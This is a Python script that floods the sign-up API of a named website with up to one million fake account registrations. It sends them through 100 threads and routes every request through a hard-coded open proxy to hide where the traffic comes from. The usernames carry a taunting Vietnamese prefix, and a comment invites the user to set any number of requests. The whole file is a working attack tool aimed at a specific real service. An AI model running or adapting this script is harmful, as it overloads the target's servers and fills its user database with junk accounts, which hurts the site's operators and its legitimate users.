import requests
import random
import string
from concurrent.futures import ThreadPoolExecutor

proxy = "http://105.225.53.124:3128"
proxies = {"http": proxy, "https": proxy}
url = "https://ai-interview.com.vn/api/auth/sign-up"

def random_string(length=6):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))

def send_request(i):
    username = f"fix_di_nhieu_bug_lam{i}_{random_string()}"
    email = f"{username}@example.com"
    password = "12345678"

    payload = {
        "fullName": username,
        "username": username,
        "email": email,
        "password": password
    }

    try:
        response = requests.post(url, json=payload, proxies=proxies, timeout=10)
        print(f"[{i}] {email} | Status: {response.status_code}")
    except requests.RequestException as e:
        print(f"[{i}] ERROR: {email} | {e}")

if __name__ == "__main__":
    total = 1000000 # hoặc bao nhiêu bạn cần
    with ThreadPoolExecutor(max_workers=100) as executor:
        executor.map(send_request, range(1, total + 1))
